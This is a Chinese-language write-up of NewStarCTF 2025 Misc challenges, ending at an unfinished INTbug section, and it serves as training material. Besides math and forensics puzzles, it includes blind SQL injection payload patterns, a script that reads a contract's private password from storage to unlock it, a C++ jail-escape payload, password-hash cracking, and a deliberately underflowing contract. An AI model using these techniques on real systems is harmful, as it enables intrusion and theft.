101        is_identity_col = all(table[j][i] == j for j in range(n))
102        if is_identity_row and is_identity_col:
103            identity_label = i
104            break
105
106    if identity_label == -1:
107        log.error("Could not find identity element!")
108        return None
109
110    # 3. 计算所有元素的阶
111    element_orders = []
112    for i in range(n):
113        order = 1
114        current = i
115        while current != identity_label:
116            current = table[current][i]
117            order += 1
118        element_orders.append(order)
119
120    # 4. 生成指纹
121    fingerprint = (n, is_abelian, tuple(sorted(element_orders)))
122    log.info(f"Generated fingerprint: {fingerprint}")
123
124    # 5. 在库中查找指纹
125    group_name = FINGERPRINTS.get(fingerprint)
126
127    return group_name
128
129def main():
130    p = remote(HOST, PORT)
131
132    p.recvuntil(b"get the flag.\n\n")
133
134    for i in range(ROUNDS_NEEDED):
135        log.info(f"--- Round {i+1}/{ROUNDS_NEEDED} ---")
136
137        data = p.recvuntil(b"Your answer (e.g., C4, Z6, S3, D4, V4, Q8, A4, S4): ")
138
139        table = parse_table(data)
140        if not table:
141            log.error("Failed to parse Cayley table. Exiting.")
142            p.close()
143            return
144
145        log.info(f"Parsed table of order {len(table)}")
146
147        group_name = identify_group(table)
148
149        if group_name:
150            log.success(f"Identified group as: {group_name}")
151            p.sendline(group_name.encode())
152            feedback = p.recvline().decode().strip()
153            log.info(f"Server feedback: {feedback}")
154            if "Incorrect" in feedback:
155                log.error("Server reported incorrect answer. Something is wrong with the logic or fingerprints.")
156                break
157            p.recvline()
158        else:
159            log.error("Could not identify the group.")
160            p.close()
161            return
162
163    log.success("All rounds completed! Receiving flag...")
164    p.recvuntil(b"flag: ")
165    flag = p.recvline().decode().strip()
166    log.success(f"FLAG: {flag}")
167
168    p.close()
169
170if __name__ == "__main__":
171    main()
```

#### FLAG

flag

```
🚩flag{I_v3_b3c0m3_@n_e^3Rt_in_gr0up_7h30ry_@Ft3r_5o1ving_7hi5_+++bl3m!!!}
```

### DLP_1

#### Challenge

> sagemath中好像有现成的工具？
>
> 【难度：简单】

#### Solution

**加密逻辑分析**

1. **代码流程**:

   - 脚本将一个长度为 18 字节的 `flag` 核心内容 (`inner`) 分成了 3 个 6 字节长的部分 (`parts`)
   - 对于每个部分，脚本执行了以下操作：
     1. 将 6 字节的 `part` 转换为一个大整数 `x` (`bytes_to_long`)
     2. 生成一个 48 位的素数 `p`
     3. 找到 `p` 的一个原根 `g`
     4. 计算 `h = pow(g, x, p)`，即 `h ≡ g^x (mod p)`
   - 最后输出三组 `(p, g, h)` 的值
2. **核心问题**:
   我们的任务是根据已知的 `p`, `g`, `h`，反向求解出 `x`

   具体来说，我们需要解三个独立的离散对数方程：

   - `5^x₀ ≡ 78860859934701 (mod 189869646048037)`
   - `3^x₁ ≡ 89478248978180 (mod 255751809593851)`
   - `3^x₂ ≡ 81479747246082 (mod 216690843046819)`
3. **解决方法**:
   离散对数问题在通用情况下是困难的，但当模数 `p` 相对较小时我们可以使用一些算法来解决它：

   - 模数 `p` 是 48 位的，这意味着 `p` 的大小约在 `2^47` 到 `2^48` 之间
   - 对于这个规模的数字，BSGS 算法是一个非常有效的解决方法，该算法的时间复杂度和空间复杂度都是 `O(sqrt(p))`

**大步小步算法 (BSGS) 简介**

我们要解 `g^x ≡ h (mod p)`：

1. 令 `m = ceil(sqrt(p-1))`，其中 `ceil` 是向上取整
2. 我们可以把 `x` 表示为 `x = i*m - j`，其中 `0 <= i,j < m`
3. 方程变为 `g^(i*m - j) ≡ h (mod p)`
4. 整理得 `(g^m)^i ≡ h * g^j (mod p)`
5. **小步 (Baby Steps)**：我们计算右边的 `h * g^j` 对于所有 `j` (`0 <= j < m`) 的值，并将结果 `{ (h * g^j mod p) : j }` 存入一个哈希表中
6. **大步 (Giant Steps)**：我们计算左边的 `(g^m)^i` 对于所有 `i` (`1 <= i <= m`) 的值，并在哈希表中查找
7. 一旦找到匹配项，即 `(g^m)^i` 的值在哈希表中，我们就找到了对应的 `i` 和 `j`
8. 最终解 `x = i*m - j`

*注意：`x` 也可以表示为 `x = i*m + j`，这样方程变为 `g^j ≡ h * (g^-m)^i (mod p)`。两种形式都可以，实现上略有不同但原理一致。第二种形式更常见，因为它避免了在“大步”中计算 `h` 的逆。*

python

```python
1from Crypto.Util.number import long_to_bytes
2from math import isqrt
3
4def bsgs(g, h, p):
5    N = p - 1  # 模 p 的乘法群的阶
6    m = isqrt(N) + 1
7
8    # Baby steps: 计算 g^j 并存储在哈希表中
9    baby_steps = {}
10    val = 1
11    for j in range(m):
12        if val not in baby_steps:
13            baby_steps[val] = j
14        val = (val * g) % p
15
16    # Giant steps: 计算 h * (g^-m)^i 并查找
17    # 首先计算 g 的逆的 m 次方: g^(-m) mod p
18    g_inv_m = pow(g, -m, p)
19
20    giant_step_val = h
21    for i in range(m):
22        if giant_step_val in baby_steps:
23            j = baby_steps[giant_step_val]
24            return i * m + j
25        giant_step_val = (giant_step_val * g_inv_m) % p
26
27    return None # 如果没有找到解
28
29p_list = [189869646048037, 255751809593851, 216690843046819]
30g_list = [5, 3, 3]
31h_list = [78860859934701, 89478248978180, 81479747246082]
32
33# 存储解出的每个部分
34inner_parts = []
35
36# 循环解出每一个 x
37for i in range(3):
38    p = p_list[i]
39    g = g_list[i]
40    h = h_list[i]
41
42    print(f"[*] Solving for part {i}: g^{{x}} ≡ h (mod p)")
43    print(f"    g = {g}, h = {h}, p = {p}")
44
45    # 使用 BSGS 求解 x
46    x = bsgs(g, h, p)
47    print(f"    Found x = {x}")
48
49    # 将 x 转换回 6 字节的字符串
50    # 原始脚本中每部分长度为 n = 18 // 3 = 6
51    part_bytes = long_to_bytes(x, 6)
52    print(f"    Converted to bytes: {part_bytes}")
53    inner_parts.append(part_bytes)
54    print("-" * 20)
55
56inner_flag = b''.join(inner_parts)
57flag = b'flag{' + inner_flag + b'}'
58
59print(flag.decode())
```

#### FLAG

flag

```
🚩flag{I_l0v3_DLPPPPP^.^!}
```

# Week 3

## Misc

### 日志分析-盲辨海豚

#### Challenge

> 城邦附近的水域突然出现了成群的海豚，导致城邦原本的海豚群被冲散。城邦的海豚会在半夜发出不同的回响，现在需要挑战者们通过声音帮助城邦找回走丢的海豚们
>
> 【难度：简单】

#### Solution

日志文件记录了**布尔盲注（Boolean-Based Blind SQL Injection）**攻击。攻击者通过构造 `AND` 后面的逻辑条件（如 `length(database())=4`）来判断条件的真假。

原理：

1. **构造真/假问题**：在 SQL 查询中注入一个逻辑判断语句
2. **观察响应差异**：
   - 条件为 **真** 返回一个特定内容或状态的页面
   - 条件为 **假** 返回另一个不同的内容或状态的页面
3. **推断信息**：通过观察响应的差异逐个字符地推断出数据库信息

在题目日志中可以看到：

- 当条件为 **假** 时（例如 `length(database())=3`），响应体的大小为 **22** 字节
- 当条件为 **真** 时（例如 `length(database())=4`），响应体的大小为 **6** 字节

因此 **响应大小为 6** 就是判断“真”的标志，可以利用这个标志来找出所有成功的猜测，拼起来就是 flag 了

python

```python
1import re
2import urllib.parse
3from collections import defaultdict
4
5def analyze_blind_sql_log(log_file_path):
6    """
7    分析布尔盲注攻击的日志文件
8    """
9    # 根据日志分析，响应体大小为'6'表示SQL条件为真
10    TRUE_RESPONSE_SIZE = '6'
11
12    with open(log_file_path, 'r', encoding='utf-8') as f:
13        lines = f.readlines()
14
15    # 预处理日志，筛选出所有表示“真”的URL请求
16    true_urls = []
17    for line in lines:
18        if f' 200 {TRUE_RESPONSE_SIZE}' in line:
19            log_match = re.search(r'"GET (.*?) HTTP/1\.1"', line)
20            if log_match:
21                decoded_url = urllib.parse.unquote(log_match.group(1))
22                true_urls.append(decoded_url)
23
24    print(f"找到 {len(true_urls)} 条表示“条件为真”的日志记录。\n")
25
26    # --- 1. 分析数据库信息 ---
27    db_name_chars = {}
28    db_name_len = 0
29    database_name = ""
30    for url in true_urls:
31        if (db_len_match := re.search(r'length\(database\(\)\)=(\d+)', url)):
32            db_name_len = int(db_len_match.group(1))
33
34        if (db_char_match := re.search(r'ascii\(substr\(database\(\),(\d+),1\)\)=(\d+)', url)):
35            pos, ascii_val = map(int, db_char_match.groups())
36            db_name_chars[pos] = chr(ascii_val)
37
38    if db_name_chars:
39        database_name = "".join(v for k, v in sorted(db_name_chars.items()))
40        print(f"[+] 发现数据库名称: {database_name}")
41        print(f"    - 确认长度: {db_name_len}")
42    else:
43        print("[-] 未能从日志中解析出数据库名称。")
44        return
45
46    # --- 2. 分析表信息 ---
47    table_name_chars = defaultdict(dict)
48    for url in true_urls:
49        if (table_char_match := re.search(r"ascii\(substr\(\(select table_name from .*? limit (\d+),1\),(\d+),1\)\)=(\d+)", url)):
50            index, pos, ascii_val = map(int, table_char_match.groups())
51            table_name_chars[index][pos] = chr(ascii_val)
52
53    tables = {}  # 结构: {表名: { 'columns': {...}, 'column_names': [...] }}
54    if table_name_chars:
55        print(f"\n[+] 在数据库 '{database_name}' 中发现 {len(table_name_chars)} 个表:")
56        for index, chars in sorted(table_name_chars.items()):
57            name = "".join(v for k, v in sorted(chars.items()))
58            tables[name] = {'columns': defaultdict(dict)}
59            print(f"    - {name}")
60
61    # --- 3. 分析列信息并存储列名 ---
62    for url in true_urls:
63        match = re.search(r"ascii\(substr\(\(select column_name from .*?table_name\s*=\s*'(\w+)'.*?limit (\d+),1\),(\d+),1\)\)\s*=\s*'?(\d+)'?", url)
64        if match:
65            table_name, index, pos, ascii_val = match.groups()
66            if table_name in tables:
67                tables[table_name]['columns'][int(index)][int(pos)] = chr(int(ascii_val))
68
69    for table_name, data in tables.items():
70        if data['columns']:
71            print(f"\n[+] 表 '{table_name}' 的列信息:")
72            assembled_columns = []
73            for index, chars in sorted(data['columns'].items()):
74                col_name = "".join(v for k, v in sorted(chars.items()))
75                print(f"    - {col_name}")
76                assembled_columns.append(col_name)
77            # 将解析出的列名列表存回字典
78            tables[table_name]['column_names'] = assembled_columns
79
80    # --- 4. 分析和提取每个表每个列的数据 ---
81    extracted_data = defaultdict(dict)
82
83    for table_name, table_data in tables.items():
84        for column_name in table_data.get('column_names', []):
85            # 构建正则表达式，匹配当前表和列的数据提取日志
86            pattern = re.compile(
87                fr"ascii\(substr\(\(select {column_name} from {database_name}\.{table_name}\),(\d+),1\)\)\s*=?\s*'?(\d+)'?"
88            )
89
90            temp_chars = {}
91            for url in true_urls:
92                match = pattern.search(url)
93                if match:
94                    pos, ascii_val = map(int, match.groups())
95                    temp_chars[pos] = chr(int(ascii_val))
96
97            if temp_chars:
98                value = "".join(v for k, v in sorted(temp_chars.items()))
99                extracted_data[table_name][column_name] = value
100
101    # --- 5. 打印提取的数据 ---
102    if not extracted_data:
103        print("    - 未能从任何表中提取到具体数据。")
104    else:
105        for table, cols in extracted_data.items():
106            print(f"\n[+] 表 '{table}' 中的数据:")
107            # 检查是否有数据被提取
108            has_data = False
109            for col, val in cols.items():
110                if val:
111                    print(f"    - 列 '{col}': {val}")
112                    has_data = True
113            if not has_data:
114                print("    - (未在此表中找到具体数据条目)")
115
116if __name__ == "__main__":
117    LOG_FILENAME = "blindsql.log"
118    analyze_blind_sql_log(LOG_FILENAME)
```

#### FLAG

flag

```
🚩flag{SQL_injection_logs_are_very_easy}
```

### 流量分析-S7的秘密

#### Challenge

> 人们在虚拟大陆逐渐适应，为了更好的生活，城邦们正在大力发展第二产业。但是一个陈旧的机器突然接收到了信号，值班的工人们紧急捕获了信号发生后的信息，挑战者们可以帮助工业破译接收到的信息吗？请将信息放在flag{}内提交
>
> 【难度：简单】

#### Solution

这段流量的核心是一系列从客户端 (`192.168.0.100`) 发往PLC (`192.168.0.25`) 的 **写变量(Write Var)** 操作

1. 分析所有客户端发出的写变量请求（即报文3, 5, 7, 9…），并提取出两个关键信息：
   - 写入的目标地址 (Byte Address)
   - 写入的数据 (Data)
2. 注意到这些写入操作的目标地址并不是按顺序的，而是被打乱的，因此我们需要根据内存地址来重新排列这些数据：

| 报文帧号 | 写入的字节地址 | 写入的16进制数据 | 对应的ASCII字符 |
| --- | --- | --- | --- |
| 3 | 0 | `0049` | I |
| 21 | 2 | `0049` | I |
| 7 | 4 | `004f` | O |
| 23 | 6 | `0054` | T |
| 29 | 8 | `005f` | _ |
| 31 | 10 | `0069` | i |
| 27 | 12 | `006d` | m |
| 5 | 14 | `0070` | p |
| 19 | 16 | `006f` | o |
| 25 | 18 | `0072` | r |
| 9 | 20 | `0074` | t |
| 11 | 22 | `0061` | a |
| 15 | 24 | `006e` | n |
| 13 | 26 | `0074` | t |
| 17 | 28 | `0021` | ! |

4. 将重新排序后的 ASCII 字符拼接起来得到 `IIOT_important!`

#### FLAG

flag

```
🚩flag{IIOT_important!}
```

### 区块链-以太坊的约定

#### Challenge

> 城邦附近开了一家存储链子的工坊，快来看看吧！
>
> 本题由多个小问题组成，得到各个小问题答案后用下划线”_“拼接即可
>
> 1.注册小狐狸钱包，并提交小狐狸钱包助记词个数
>
> 2.1145141919810 Gwei等于多少ETH （只保留整数）
>
> 3.查询此下列账号第一次交易记录的时间，提交年月日拼接，如20230820
>
> 0x949F8fc083006CC5fb51Da693a57D63eEc90C675
>
> 4.使用remix编译运行附件中的合约，将输出进行提交
>
> 【难度：中等】

#### Solution

###### 1

常识，12 个

###### 2

常识，查下就知道这个单位怎么换算了，1145 ETH

###### 3

首先出题人大概率不会花真金白银来出题，那就排除掉主网了，前面的问题问的都是以太坊的，那很明显是以太坊的测试网了，那么在众多测试网中最出名的一个当然就是 Sepolia 啦， [Sepolia Transaction Hash: 0x26cf6de9d7… | Etherscan](https://sepolia.etherscan.io/tx/0x26cf6de9d7a939f9cf09ccc0059455f58991da32d166c45cb011fcbba4fba7a4)，Jun-14-2024 06:01:48 AM UTC

###### 4

solidity

```solidity
1// SPDX-License-Identifier: MIT
2pragma solidity ^0.8.0;
3
4contract SimpleOperation {
5    function getResult() public pure returns (string memory) {
6        uint a = 10;
7        uint b = 5;
8        uint sum = a + b;
9        uint product = a * b;
10        if (sum > product) {
11        }
12        return "solidity";
13    }
14}
```

不跑也行，一眼看到 `return "solidity";`，solidity

#### FLAG

flag

```
🚩flag{12_1145_20240614_solidity}
```

# Week 4

## Misc

### 区块链-智能合约

#### Challenge

> 如果你想和工坊签订合约，就来这个地址找它吧！
> 合约地址：0x88DC8f1de5Ff74d644C1a1defDc54869E5Ce3c08 合约在 sepolia 测试链上进行
> 【难度：简单】

SimpleVault2.0_user.sol

solidity

```solidity
1// SPDX-License-Identifier: MIT
2pragma solidity ^0.8.0;
3
4contract SimpleVault {
5    string private flag = "flag{fake_flag}";
6    uint256 private password = 0x0721;
7
8    // 使用映射来记录每个地址的解锁状态
9    mapping(address => bool) public unlocked;
10
11    function unlock(uint256 _password) external {
12        // 检查当前调用者是否已经解锁，如果已经解锁，则无需再次操作
13        require(!unlocked[msg.sender], "Already unlocked!");
14        if (_password == password) {
15            // 只修改当前调用者（msg.sender）的解锁状态
16            unlocked[msg.sender] = true;
17        }
18    }
19
20    function getFlag() external view returns (string memory) {
21        // 检查当前调用者是否已解锁
22        require(unlocked[msg.sender], "Vault is locked. Unlock it first!");
23        return flag;
24    }
25}
```

#### Solution

python

```python
1import os
2import json
3from web3 import Web3
4from dotenv import load_dotenv
5
6# --- 1. 配置 ---
7load_dotenv()
8NODE_URL = os.getenv("SEPOLIA_RPC_URL")
9PRIVATE_KEY = os.getenv("PRIVATE_KEY")
10
11# 题目合约地址
12CONTRACT_ADDRESS = "0x88DC8f1de5Ff74d644C1a1defDc54869E5Ce3c08"
13
14# SimpleVault 合约的 ABI
15ABI = json.loads('''
16[
17    {
18        "inputs": [],
19        "name": "getFlag",
20        "outputs": [
21            {
22                "internalType": "string",
23                "name": "",
24                "type": "string"
25            }
26        ],
27        "stateMutability": "view",
28        "type": "function"
29    },
30    {
31        "inputs": [
32            {
33                "internalType": "uint256",
34                "name": "_password",
35                "type": "uint256"
36            }
37        ],
38        "name": "unlock",
39        "outputs": [],
40        "stateMutability": "nonpayable",
41        "type": "function"
42    },
43    {
44        "inputs": [
45            {
46                "internalType": "address",
47                "name": "",
48                "type": "address"
49            }
50        ],
51        "name": "unlocked",
52        "outputs": [
53            {
54                "internalType": "bool",
55                "name": "",
56                "type": "bool"
57            }
58        ],
59        "stateMutability": "view",
60        "type": "function"
61    }
62]
63''')
64
65# --- 2. 连接到以太坊 ---
66w3 = Web3(Web3.HTTPProvider(NODE_URL))
67
68# 加载账户
69my_account = w3.eth.account.from_key(PRIVATE_KEY)
70w3.eth.default_account = my_account.address
71
72# --- 3. 与合约交互 ---
73# 创建合约实例
74contract = w3.eth.contract(address=w3.to_checksum_address(CONTRACT_ADDRESS), abi=ABI)
75
76def send_and_wait_transaction(tx):
77    """签名、发送交易并等待其完成"""
78    signed_tx = w3.eth.account.sign_transaction(tx, private_key=PRIVATE_KEY)
79    tx_hash = w3.eth.send_raw_transaction(signed_tx.raw_transaction)
80    print(f"  交易已发送, 哈希: {tx_hash.hex()}")
81    receipt = w3.eth.wait_for_transaction_receipt(tx_hash)
82    print(f"  交易已确认, 区块号: {receipt.blockNumber}")
83    return receipt
84
85# --- 4. 攻击 ---
86try:
87    # --- 步骤 1: 读取私有变量 `password` ---
88    print("\n[步骤 1] 读取合约 storage slot 1 以获取密码")
89
90    password_slot = 1
91    storage_data = w3.eth.get_storage_at(w3.to_checksum_address(CONTRACT_ADDRESS), password_slot)
92
93    # 将读取到的 bytes32 数据转换为整数
94    password_value = w3.to_int(storage_data)
95
96    print(f"  从 slot {password_slot} 读取到原始数据 (hex): {storage_data.hex()}")
97    print(f"  解码后的密码 (十进制): {password_value}")
98
99    # --- 步骤 2: 调用 unlock 函数 ---
100    print(f"\n[步骤 2] 使用密码 {password_value} 调用 unlock() 函数")
101
102    unlock_tx = contract.functions.unlock(password_value).build_transaction({
103        'from': my_account.address,
104        'nonce': w3.eth.get_transaction_count(my_account.address),
105        'gas': 100000,
106        # gas 价格策略，适用于 EIP-1559
107        'maxFeePerGas': w3.eth.gas_price + w3.to_wei('5', 'gwei'),
108        'maxPriorityFeePerGas': w3.to_wei('2', 'gwei')
109    })
110
111    # 发送交易并等待确认
112    send_and_wait_transaction(unlock_tx)
113    print("  成功调用 unlock()")
114
115    # --- 步骤 3: 调用 getFlag 函数获取 Flag ---
116    print("\n[步骤 3] 调用 getFlag() 函数获取 Flag")
117
118    # 调用 view 函数不需要发送交易
119    flag = contract.functions.getFlag().call()
120    print(flag)
121
122
123except Exception as e:
124    print(f"发生错误: {e}")
```

#### FLAG

flag

```
🚩flag{E4sy_S0lidity_D3v_F1a9_C0d3_4ud1t}
```

### 应急响应-初识

#### Challenge

> 欢迎来到第四周。在前三周的挑战中，你已经掌握了基础的日志分析、流量分析、osint能力，请挑战者们集中所有力量，打开这扇应急响应大门吧！
> 城邦的图片托管服务平台遭受到恶意攻击，请挑战中们协助临时工清理处置，完成报告。
> 用户名：Administrator 密码：Newst@r
> flag{木马连接密码_创建账号工具发布时间(年-月-日)_影子用户密码}
> 【难度：中等】

#### Solution

![NewStarCTF2025-8](./images/09.webp)

木马连接密码：rebeyond

![NewStarCTF2025-9](./images/10.webp)

影子用户密码：Ns2025

![NewStarCTF2025-10](./images/11.webp)

在桌面找到影子用户账号创建工具，搜索看可以找到 [Release v 0.2 · wgpsec/CreateHiddenAccount](https://github.com/wgpsec/CreateHiddenAccount/releases/tag/0.2)，v0.2的发布时间是 Jan 18, 2022

#### FLAG

flag

```
🚩flag{rebeyond_2022-01-18_Ns2025}
```

### jail-Neuro jail

#### Challenge

> Neuro 打 osu 的时候被关进 jail 了！一定是 Evil 干的，快点帮帮 Neuro 逃出 jail！【如果出现乱码问题，请在终端输入 chcp 65001】
> 【难度：简单】

jail.py

python

```python
1import sys, base64, subprocess, os
2sys.stdout.reconfigure(encoding='utf-8') if hasattr(sys.stdout, 'reconfigure') else None
3
4BANNER = """
5╔══════════════════════════════════════════════════════════════════════════════╗
6║                                                                              ║
7║    ███╗   ██╗███████╗██╗    ██╗    ███████╗████████╗ █████╗ ██████╗          ║
8║    ████╗  ██║██╔════╝██║    ██║    ██╔════╝╚══██╔══╝██╔══██╗██╔══██╗         ║
9║    ██╔██╗ ██║█████╗  ██║ █╗ ██║    ███████╗   ██║   ███████║██████╔╝         ║
10║    ██║╚██╗██║██╔══╝  ██║███╗██║    ╚════██║   ██║   ██╔══██║██╔══██╗         ║
11║    ██║ ╚████║███████╗╚███╔███╔╝    ███████║   ██║   ██║  ██║██║  ██║         ║
12║    ╚═╝  ╚═══╝╚══════╝ ╚══╝╚══╝     ╚══════╝   ╚═╝   ╚═╝  ╚═╝╚═╝  ╚═╝         ║
13║                                                                              ║
14║                            PYTHON JAIL CHALLENGE                             ║
15║                                                                              ║
16║                     Welcome to the NewStar CTF Python Jail!                  ║
17║                                                                              ║
18║                        ┌─────────────────────────────┐                       ║
19║                        │     MISSION BRIEFING:       │                       ║
20║                        │                             │                       ║
21║                        │    Escape the waf jail      │                       ║
22║                        │                             │                       ║
23║                        └─────────────────────────────┘                       ║
24║                                                                              ║
25║                                                                              ║
26║                             Good luck, NewStar!                              ║
27║                                                                              ║
28╚══════════════════════════════════════════════════════════════════════════════╝
29"""
30
31
32def jail(code):
33  if (len(code) > 200):
34    exit("Code too long!")
35  blacklist = [
36    "(", ")", "[", "]", "{", "}", "<", ">"
37  ]
38  for word in blacklist:
39    if word in code:
40      exit("Blacklisted word found: " + word)
41
42print(BANNER)
43content = base64.b64decode(input("Input your base64 content: ").encode()).decode("utf-8")
44
45jail(content)
46
47with open("./template_cpp.cpp", "r") as f: template = f.read()
48template = template.replace("/* YOUR CODE HERE */", content)
49with open("./temp.cpp", "w") as f: f.write(template)
50
51try:
52  if (os.path.exists("./temp")): subprocess.run(["rm", "./temp"], timeout=2)
53  res = subprocess.run(["g++", "./temp.cpp", "-o", "./temp", "-std=c++11"], timeout=2)
54  if res.returncode != 0:
55    exit("Compilation failed!")
56  result = subprocess.run(["./temp"], capture_output=True, text=True, timeout=2)
57  output = result.stdout
58  print("Program output:\n" + output)
59  if "NewStar!!!" in output: f = open("./flag", "r"); print(f.read())
60except subprocess.TimeoutExpired:
61  print("Execution timed out!")
```

template_cpp.cpp

cpp

```cpp
1#include <iostream>
2#include <string>
3
4int main() {
5  /* YOUR CODE HERE */
6  std::string s = "NoWay";
7  std::cout << s;
8  return 0;
9}
```

#### Solution

在C++预处理阶段，如果一行的最后一个字符是反斜杠 \，预处理器会把它和下一行物理地拼接成一个逻辑行。合并后的逻辑行在预处理器看来是这样的：std::string s = “NewStar”; // std::string s = “NoWay”;
这样就可以把下一行给注释了

因此可以鼓构造 payload：`std::string s = "NewStar!!!"; //\`

base64 编码后得到：`c3RkOjpzdHJpbmcgcyA9ICJOZXdTdGFyISEhIjsgLy9c`

text

```
1╔══════════════════════════════════════════════════════════════════════════════╗
2║                                                                              ║
3║    ███╗   ██╗███████╗██╗    ██╗    ███████╗████████╗ █████╗ ██████╗          ║
4║    ████╗  ██║██╔════╝██║    ██║    ██╔════╝╚══██╔══╝██╔══██╗██╔══██╗         ║
5║    ██╔██╗ ██║█████╗  ██║ █╗ ██║    ███████╗   ██║   ███████║██████╔╝         ║
6║    ██║╚██╗██║██╔══╝  ██║███╗██║    ╚════██║   ██║   ██╔══██║██╔══██╗         ║
7║    ██║ ╚████║███████╗╚███╔███╔╝    ███████║   ██║   ██║  ██║██║  ██║         ║
8║    ╚═╝  ╚═══╝╚══════╝ ╚══╝╚══╝     ╚══════╝   ╚═╝   ╚═╝  ╚═╝╚═╝  ╚═╝         ║
9║                                                                              ║
10║                            PYTHON JAIL CHALLENGE                             ║
11║                                                                              ║
12║                     Welcome to the NewStar CTF Python Jail!                  ║
13║                                                                              ║
14║                        ┌─────────────────────────────┐                       ║
15║                        │     MISSION BRIEFING:       │                       ║
16║                        │                             │                       ║
17║                        │    Escape the waf jail      │                       ║
18║                        │                             │                       ║
19║                        └─────────────────────────────┘                       ║
20║                                                                              ║
21║                                                                              ║
22║                             Good luck, NewStar!                              ║
23║                                                                              ║
24╚══════════════════════════════════════════════════════════════════════════════╝
25
26Input your base64 content: c3RkOjpzdHJpbmcgcyA9ICJOZXdTdGFyISEhIjsgLy9c
27Program output:
28NewStar!!!
29flag{58f8cf0b-9c3d-44dd-9757-1935ef568af9}
```

#### FLAG

flag

```
🚩flag{58f8cf0b-9c3d-44dd-9757-1935ef568af9}
```

# Week 5

## Misc

### 应急响应-把你mikumiku掉-1

#### Challenge

> 城邦为世界第一公主殿下搭建了网站，突然受到了CVE组织的攻击，你能帮城邦对服务器进行排查吗
> 解压密码：d93e2cb85b2a51ef40e86e4bd6df0b14
> 账号：newstar 密码：newstar
> 请问攻击者使用的漏洞编号是？flag{漏洞编号}
> 【难度：中等】

#### Solution

在 `/home/newstar/.bash_history` 发现修改了 `/etc/systemd/system/tomcat.service`，怀疑是 tomcat 的洞，直接在搜索引擎搜索 “tomcat cve 2025” 找到 RCE 漏洞 CVE-2025-24813，一试就出来了

#### FLAG

flag

```
🚩flag{CVE-2025-24813}
```

### 应急响应-把你mikumiku掉-2

#### Challenge

> flag{木马连接密码_恶意用户密码}
> tips:用户密码是六位特定范围内的字母构成
> 【难度：中等】

#### Solution

吐槽一下这题的 tips 放得有点晚

先找到恶意用户是 mikuu，首次登录时间为 2025-10-17 13:28:23

![NewStarCTF2025-11](./images/12.webp)

在时间线上找 2025-10-17 13:28:23 前面一点的内容

![NewStarCTF2025-12](./images/13.webp)

找到木马 mikuu.jsp，连接密码是 `miiikuuu`

![NewStarCTF2025-13](./images/14.webp)

拿到该用户的密码哈希 `$y$j9T$gCRCetfmd6EZeGuAZkRfn0$uZ/dNiHtjvkJDNfwMoGkJYiOkVV4UW4K0uzNr5FBeO8`，将其写入 hash.txt 备用

根据提示用户密码是六位特定范围内的字母构成，猜测特定范围内的字母（也就是字符集）是 `miku`，写脚本生成字典

python

```python
1import itertools
2with open('wordlist.txt', 'w') as f:
3    for p in itertools.product('miku', repeat=6):
4        f.write(''.join(p) + '\n')
```

然后用 JtR 爆破：

text

```
1john --wordlist=wordlist.txt --format=crypt hash.txt
2Using default input encoding: UTF-8
3Loaded 1 password hash (crypt, generic crypt(3) [?/64])
4Cost 1 (algorithm [1:descrypt 2:md5crypt 3:sunmd5 4:bcrypt 5:sha256crypt 6:sha512crypt]) is 0 for all loaded hashes
5Cost 2 (algorithm specific iterations) is 1 for all loaded hashes
6Will run 16 OpenMP threads
7Press 'q' or Ctrl-C to abort, almost any other key for status
8miiiku           (mikuu)
91g 0:00:00:04 DONE (2025-10-27 19:01) 0.2490g/s 95.61p/s 95.61c/s 95.61C/s mimkmm..miiuuu
10Use the "--show" option to display all of the cracked passwords reliably
11Session completed
```

得到恶意用户的密码 `mikuu`

#### FLAG

flag

```
🚩flag{miiikuuu_miiiku}
```

### 应急响应-把你mikumiku掉-3

#### Challenge

> 被加密文件里面的内容是什么？
> 【难度：中等】

#### Solution

在 `/home/mikuu` 找到加密程序和加密文件

![NewStarCTF2025-14](./images/15.webp)

mcp 一把梭了

![NewStarCTF2025-15](./images/16.webp)

python

```python
1from Crypto.Cipher import AES
2from Crypto.Util.Padding import unpad
3
4KEY = bytes.fromhex("12 34 56 78 9A BC DE F0 11 22 33 44 55 66 77 88".replace(" ", ""))
5IV  = bytes.fromhex("19 19 81 01 14 51 40 EF FE DC BA 98 76 54 32 10".replace(" ", ""))
6
7with open("flag.miku", "rb") as f:
8    iv_file = f.read(16)
9    ciphertext = f.read()
10
11    cipher = AES.new(KEY, AES.MODE_CBC, IV)
12    plaintext = unpad(cipher.decrypt(ciphertext), 16)
13
14print(plaintext)
```

#### FLAG

flag

```
🚩flag{Miku_miku_oo_ee_oo}
```

### 区块链-INTbug

#### Challenge

> 合约地址：0xB6748b3B308b382E28438cc72872e2D70369D90b
> 【难度：简单】

solidity

```solidity
1// SPDX-License-Identifier: MIT
2pragma solidity ^0.8.0;
3
4contract SimpleOverflowVault {
5    string private flag = "flag{fake_fake_fake}";
6
7    mapping(address => bool) public unlocked;
8    mapping(address => uint256) public userPoints;
9    uint256 public totalPoints;
10    mapping(address => uint256) private userSpentPoints;
11
12    event PointsAdded(address indexed user, uint256 points);
13    event PointsUsed(address indexed user, uint256 points);
14
15    constructor() {
16        totalPoints = 0;
17        userSpentPoints[msg.sender] = 1000;
18    }
19
20    function addPoints(uint256 points) external {
21        require(points > 0, "Points must be greater than 0");
22
23        if (userSpentPoints[msg.sender] == 0) {
24            userSpentPoints[msg.sender] = 1000;
25        }
26
27        userPoints[msg.sender] += points;
28        totalPoints += points;
29
30        emit PointsAdded(msg.sender, points);
31    }
32
33    function usePoints(uint256 points) external {
34        require(points > 0, "Points must be greater than 0");
35        require(userPoints[msg.sender] >= points, "Insufficient points");
36
37        if (userSpentPoints[msg.sender] == 0) {
38            userSpentPoints[msg.sender] = 1000;
39        }
40
41        userPoints[msg.sender] -= points;
42
43        unchecked {
44            totalPoints -= points;
45            userSpentPoints[msg.sender] -= points;
46        }
47
48        if (userSpentPoints[msg.sender] > 1000) {
49            unlocked[msg.sender] = true;
50        }
51
52        emit PointsUsed(msg.sender, points);
53    }
54
55    function getFlag() external view returns (string memory) {
56        require(unlocked[msg.sender], "Vault is locked. Trigger integer underflow first!");
57        return flag;
58    }
59
60    function getSpentPoints() external view returns (uint256) {
61        return userSpentPoints[msg.sender] == 0 ? 1000 : userSpentPoints[msg.sender];
62    }
63
64    function resetUser() external {
65        uint256 userCurrentPoints = userPoints[msg.sender];
66
67        if (userCurrentPoints > 0) {
68            unchecked {
69                totalPoints -= userCurrentPoints;
70            }
71            userPoints[msg.sender] = 0;
72        }
73
74        userSpentPoints[msg.sender] = 1000;
75        unlocked[msg.sender] = false;
76    }
77}
```

#### Solution

吐槽一下，这题的合约地址在开赛 9 小时后才被放出…

